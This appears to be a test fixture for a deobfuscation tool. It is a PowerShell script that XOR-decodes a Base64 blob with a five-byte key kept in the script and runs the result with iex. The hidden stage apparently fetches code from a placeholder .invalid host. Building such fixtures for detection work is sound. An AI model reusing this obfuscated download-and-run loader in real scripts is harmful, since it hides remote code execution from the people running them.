# === Loupe Test File: PowerShell stage XOR-ed with a key kept in the script ===
# HARMLESS test file: the host is on the reserved .invalid domain and nothing runs.
# The key is five bytes, so a one-byte XOR guess does not find it; the
# scratchpad's XOR step with the key below does.

$key  = [Text.Encoding]::ASCII.GetBytes('L0up3')
$blob = [Convert]::FromBase64String('BXUtUBsCVQJdfC5aEBNHbH4QBB0bVRczXyVVGwQaYnQaB10gXxQUYDhCHB5UZBcdBEc8ClpfRjxUFARWYlUNEV48XBBeWiJGFBxaKB8GBFIrVUdeQz8BUlk=')
$out  = for ($i = 0; $i -lt $blob.Length; $i++) { $blob[$i] -bxor $key[$i % $key.Length] }
$code = [Text.Encoding]::UTF8.GetString([byte[]]$out)
iex $code
